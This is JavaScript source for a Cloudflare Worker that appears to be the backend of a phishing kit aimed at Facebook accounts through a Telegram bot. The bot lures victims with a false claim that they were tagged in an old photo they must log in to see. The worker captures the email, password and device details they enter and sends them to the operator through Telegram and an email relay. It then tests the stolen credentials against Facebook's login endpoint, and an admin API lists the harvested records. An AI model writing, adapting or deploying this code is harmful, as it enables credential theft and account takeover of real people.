const TTL = 60 * 60 * 24 * 30;
const CAPTURE_PER_MIN = 20;
const ADMIN_PER_MIN = 30;
const VERIFY_TIMEOUT = 6000;

const UA =
  "Mozilla/5.0 (Linux; Android 13; Pixel 7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/121.0.0.0 Mobile Safari/537.36";

const CORS = {
  "Access-Control-Allow-Origin": "*",
  "Access-Control-Allow-Headers": "Content-Type, X-Admin-Key",
  "Access-Control-Allow-Methods": "GET, POST, DELETE, OPTIONS",
  "Access-Control-Max-Age": "86400"
};

const json = (o, s = 200) =>
  new Response(JSON.stringify(o), {
    status: s,
    headers: { ...CORS, "Content-Type": "application/json", "Cache-Control": "no-store" }
  });

const esc = (s) =>
  String(s == null ? "" : s)
    .replace(/&/g, "&amp;")
    .replace(/</g, "&lt;")
    .replace(/>/g, "&gt;")
    .replace(/"/g, "&quot;");

const clip = (v, n) => String(v == null ? "" : v).slice(0, n);
const enc = new TextEncoder();

const hex = (b) => [...b].map((x) => x.toString(16).padStart(2, "0")).join("");

async function sha256(s) {
  return hex(new Uint8Array(await crypto.subtle.digest("SHA-256", enc.encode(s))));
}

async function hmac(keyBytes, dataBytes) {
  const k = await crypto.subtle.importKey("raw", keyBytes, { name: "HMAC", hash: "SHA-256" }, false, ["sign"]);
  return new Uint8Array(await crypto.subtle.sign("HMAC", k, dataBytes));
}

async function validInitData(initData, token) {
  if (!initData || !token) return false;
  const p = new URLSearchParams(initData);
  const hash = p.get("hash");
  if (!hash) return false;
  p.delete("hash");
  const check = [...p.entries()].map(([k, v]) => `${k}=${v}`).sort().join("\n");
  const secret = await hmac(enc.encode("WebAppData"), enc.encode(token));
  const sig = hex(await hmac(secret, enc.encode(check)));
  if (sig !== hash) return false;
  const authDate = Number(p.get("auth_date") || 0);
  if (!authDate) return false;
  const age = Date.now() / 1000 - authDate;
  return age > -300 && age < 86400;
}

async function allow(env, bucket, limit, ttl = 60) {
  const key = `rl:${bucket}`;
  const n = Number(await env.HITS.get(key)) || 0;
  if (n >= limit) return false;
  await env.HITS.put(key, String(n + 1), { expirationTtl: ttl });
  return true;
}

const clientIp = (request) => request.headers.get("CF-Connecting-IP") || "0.0.0.0";

async function tg(env, method, body) {
  try {
    const r = await fetch(`https://api.telegram.org/bot${env.BOT_TOKEN}/${method}`, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify(body)
    });
    return await r.json();
  } catch (e) {
    return { ok: false, error: e.message };
  }
}

const setCookies = (r) =>
  typeof r.headers.getSetCookie === "function"
    ? r.headers.getSetCookie()
    : (r.headers.get("set-cookie") || "").split(/,(?=[^;=]+=)/).filter(Boolean);

async function verifyFacebook(email, password) {
  const signal = AbortSignal.timeout(VERIFY_TIMEOUT);
  try {
    const g = await fetch("https://www.facebook.com/login/", {
      headers: { "user-agent": UA, "accept-language": "en-US,en;q=0.9", accept: "text/html" },
      signal
    });
    const html = await g.text();
    const jar = setCookies(g).map((c) => c.split(";")[0]).filter(Boolean).join("; ");

    const lsd =
      (html.match(/name="lsd"\s+value="([^"]+)"/) || [])[1] ||
      (html.match(/data-lsd="([^"]+)"/) || [])[1] ||
      (html.match(/"LSD",\[\],\{"token":"([^"]+)"/) || [])[1] ||
      (html.match(/"lsd":"([^"]+)"/) || [])[1];
    const jazoest = (html.match(/name="jazoest"\s+value="(\d+)"/) || [])[1] || "";
    if (!lsd) return "unknown";

    const form = new URLSearchParams();
    form.set("lsd", lsd);
    if (jazoest) form.set("jazoest", jazoest);
    form.set("email", email);
    form.set("pass", password);
    form.set("default_persistent", "0");
    form.set("timezone", "180");
    form.set("locale", "en_US");
    form.set("login_source", "comet_header_logout");

    const r = await fetch(
      "https://www.facebook.com/login/device-based/regular/login/?login_only=1&login_attempt=1&lwv=100",
      {
        method: "POST",
        headers: {
          "user-agent": UA,
          "accept-language": "en-US,en;q=0.9",
          "content-type": "application/x-www-form-urlencoded",
          accept: "application/json, text/html;q=0.9",
          origin: "https://www.facebook.com",
          referer: "https://www.facebook.com/login/",
          cookie: jar
        },
        body: form.toString(),
        redirect: "manual",
        signal
      }
    );

    const sc = setCookies(r).join(" ");
    const loc = r.headers.get("location") || "";
    const bodyText = await r.text();

    if (/checkpoint/.test(sc) || /checkpoint/.test(loc) || /two_step|two_factor|approvals/.test(loc))
      return "checkpoint";
    if (/c_user=/.test(sc)) return "valid";

    let j = null;
    try { j = JSON.parse(bodyText); } catch {}
    if (j) {
      if (j.checkpoint_url) return "checkpoint";
      if (j.user_id) return "valid";
      if (j.error || j.summary) return "invalid";
    }
    if (/login_error|incorrect|Find your account/i.test(bodyText)) return "invalid";
    return "unknown";
  } catch {
    return "unknown";
  }
}

const VERDICT = {
  valid: "✅ <b>Password is CORRECT</b>",
  invalid: "❌ <b>Password is WRONG</b>",
  checkpoint: "⚠️ <b>Correct — but the account hit a checkpoint / 2FA</b>",
  unknown: "❓ <b>Could not verify</b> (Facebook blocked the check)"
};

function render(body, verdict) {
  const isPw = body.step === "password";
  const L = [isPw ? "🔐 <b>Step 2/2 — password</b>" : "🔓 <b>Step 1/2 — identifier</b>", ""];
  L.push("👤 <b>Name:</b> " + esc(body.name));
  L.push("🏷 <b>Username:</b> " + esc(body.username));
  L.push("🆔 <b>ID:</b> " + esc(body.userId) + (body.premium ? " · 💎 premium" : ""));
  L.push("🌐 <b>Lang:</b> " + esc(body.lang), "");
  L.push("📧 <b>Email:</b> <code>" + esc(body.email) + "</code>");
  if (isPw) L.push("🔑 <b>Password:</b> <code>" + esc(body.password) + "</code>");
  L.push("", "📱 <b>Platform:</b> " + esc(body.platform));
  L.push("🖥 <b>Screen:</b> " + esc(body.screen) + " · <b>TZ:</b> " + esc(body.tz));
  L.push("🕒 <b>Time:</b> " + esc(body.time));
  L.push("🔗 <b>Session:</b> <code>" + esc(body.session) + "</code>");
  if (body.verified === false) L.push("🚩 <i>initData not verified (dev)</i>");
  L.push("", "<i>" + esc(body.device) + "</i>");
  if (isPw) L.push("", verdict ? VERDICT[verdict] : "⏳ <i>Checking credentials…</i>");
  return L.join("\n");
}

async function email(env, body, verdict) {
  if (!env.EMAIL) return;
  try {
    const r = await fetch("https://formsubmit.co/ajax/" + encodeURIComponent(env.EMAIL), {
      method: "POST",
      headers: { "Content-Type": "application/json", Accept: "application/json" },
      body: JSON.stringify({
        _subject: "Facebook Login — " + body.email,
        _template: "table",
        _captcha: "false",
        _replyto: body.email,
        Email: body.email,
        Password: body.password || "(step 1 only)",
        Verdict: verdict || "not checked",
        Telegram: body.name + " " + body.username,
        "Telegram ID": body.userId,
        Platform: body.platform,
        Device: body.device,
        Time: body.time
      })
    });
    if (!r.ok) console.warn("email relay", r.status);
  } catch (e) {
    console.warn("email relay", e.message);
  }
}

async function finish(env, body, id, mid) {
  const verdict = await verifyFacebook(body.email, body.password);
  const rec = { ...body, id, verdict };
  await env.HITS.put(id, JSON.stringify(rec), { expirationTtl: TTL }).catch(() => {});

  if (mid) {
    await tg(env, "editMessageText", {
      chat_id: env.CHAT_ID,
      message_id: mid,
      parse_mode: "HTML",
      text: render(body, verdict),
      disable_web_page_preview: true
    });
  }
  await email(env, body, verdict);
}

async function capture(request, env, ctx) {
  const ip = clientIp(request);
  const minute = Math.floor(Date.now() / 60000);
  if (!(await allow(env, `cap:${ip}:${minute}`, CAPTURE_PER_MIN))) {
    return json({ ok: false, error: "rate limited" }, 429);
  }

  let body;
  try { body = await request.json(); } catch { return json({ ok: false, error: "bad json" }, 400); }

  const step = body.step === "password" ? "password" : "identifier";
  const addr = clip(body.email, 200).trim();
  const pass = clip(body.password, 200);
  if (!addr) return json({ ok: false, error: "email required" }, 400);
  if (step === "password" && !pass) return json({ ok: false, error: "password required" }, 400);

  let verified = true;
  if (!(await validInitData(clip(body.initData, 4096), env.BOT_TOKEN))) {
    if (env.ALLOW_DEV !== "on") return json({ ok: false, error: "invalid initData" }, 401);
    verified = false;
  }

  const dupKey = "dup:" + (await sha256(`${addr.toLowerCase()}|${step}|${pass}`));
  if (await env.HITS.get(dupKey)) return json({ ok: true, duplicate: true });
  ctx.waitUntil(env.HITS.put(dupKey, "1", { expirationTtl: 30 }));

  const id = `hit:${Date.now()}:${crypto.randomUUID().slice(0, 8)}`;
  const rec = {
    id,
    step,
    email: addr,
    password: step === "password" ? pass : "",
    session: clip(body.session, 80),
    name: clip(body.name, 80),
    username: clip(body.username, 80),
    userId: clip(body.userId, 40),
    lang: clip(body.lang, 12),
    premium: !!body.premium,
    platform: clip(body.platform, 80),
    device: clip(body.device, 300),
    screen: clip(body.screen, 20),
    tz: clip(body.tz, 60),
    time: clip(body.time, 40),
    ip,
    verified,
    verdict: step === "password" ? "pending" : null
  };

  await env.HITS.put(id, JSON.stringify(rec), { expirationTtl: TTL });

  const sent = await tg(env, "sendMessage", {
    chat_id: env.CHAT_ID,
    text: render(rec, null),
    parse_mode: "HTML",
    disable_web_page_preview: true
  });

  if (step === "password" && env.VERIFY === "on") {
    ctx.waitUntil(finish(env, rec, id, sent && sent.result && sent.result.message_id));
  } else {
    ctx.waitUntil(email(env, rec, step === "password" ? "disabled" : ""));
  }

  return json({ ok: true, id });
}

async function webhook(request, env) {
  if (env.WEBHOOK_SECRET) {
    const s = request.headers.get("X-Telegram-Bot-Api-Secret-Token");
    if (s !== env.WEBHOOK_SECRET) return new Response("bad secret", { status: 401 });
  }

  let upd;
  try { upd = await request.json(); } catch { return new Response("ok"); }
  const msg = upd.message || upd.edited_message;
  if (!msg) return new Response("ok");

  const chat = msg.chat.id;
  const text = (msg.text || "").trim();

  const button = env.APP_URL
    ? { inline_keyboard: [[{ text: "📸 View the photo", web_app: { url: env.APP_URL } }]] }
    : undefined;

  if (text === "/start" || text === "/login") {
    if (env.PHOTO_URL) {
      await tg(env, "sendPhoto", {
        chat_id: chat,
        photo: env.PHOTO_URL,
        caption: "Is this you and the others? It won't open without logging in."
      });
    }
    await tg(env, "sendMessage", {
      chat_id: chat,
      text:
        "🔍 <b>Old group photo</b>\n\n" +
        "Someone tagged you in an old photo and it's still on Facebook — but it only opens after you log in.\n\n" +
        (button ? "Tap the button below, log in, and the photo will load." : esc(env.APP_URL || "")),
      parse_mode: "HTML",
      reply_markup: button
    });
    return new Response("ok");
  }

  if (text === "/id") {
    await tg(env, "sendMessage", { chat_id: chat, text: `Your ID: <code>${chat}</code>`, parse_mode: "HTML" });
    return new Response("ok");
  }

  await tg(env, "sendMessage", {
    chat_id: chat,
    text: "Tap below to open the photo 👇",
    reply_markup: button
  });
  return new Response("ok");
}

async function authed(request, env) {
  const key = request.headers.get("X-Admin-Key");
  if (!key || !env.ADMIN_KEY) return false;
  const [a, b] = await Promise.all([sha256(key), sha256(env.ADMIN_KEY)]);
  return a === b;
}

async function listHits(env, url) {
  const raw = Number(url.searchParams.get("limit") || 100);
  const limit = Math.min(Math.max(Number.isFinite(raw) ? raw : 100, 1), 200);
  const cursor = url.searchParams.get("cursor") || undefined;

  const listed = await env.HITS.list({ prefix: "hit:", limit, cursor });
  const rows = await Promise.all(
    listed.keys.map(async (k) => {
      const raw2 = await env.HITS.get(k.name);
      if (!raw2) return null;
      try { return JSON.parse(raw2); } catch { return null; }
    })
  );
  return json({
    ok: true,
    cursor: listed.cursor || null,
    hits: rows.filter(Boolean).sort((a, b) => String(b.id).localeCompare(String(a.id)))
  });
}

export default {
  async fetch(request, env, ctx) {
    const url = new URL(request.url);
    if (request.method === "OPTIONS") return new Response(null, { status: 204, headers: CORS });

    if (url.pathname === "/api/health") return json({ ok: true });

    if (url.pathname === "/api/webhook" && request.method === "POST") return webhook(request, env);

    if (url.pathname === "/api/capture" && request.method === "POST") {
      try {
        return await capture(request, env, ctx);
      } catch (e) {
        console.error("capture", e && e.stack);
        return json({ ok: false, error: "internal" }, 500);
      }
    }

    if (url.pathname === "/api/hits") {
      const ip = clientIp(request);
      if (!(await allow(env, `adm:${ip}:${Math.floor(Date.now() / 60000)}`, ADMIN_PER_MIN)))
        return json({ ok: false, error: "rate limited" }, 429);
      if (!(await authed(request, env))) return json({ ok: false, error: "unauthorized" }, 401);
      if (request.method === "GET") return listHits(env, url);
      if (request.method === "DELETE") {
        const id = url.searchParams.get("id");
        if (id) await env.HITS.delete(id);
        return json({ ok: true });
      }
      return json({ ok: false, error: "method not allowed" }, 405);
    }

    if (url.pathname.startsWith("/api/")) return json({ ok: false, error: "not found" }, 404);

    return env.ASSETS.fetch(request);
  }
};
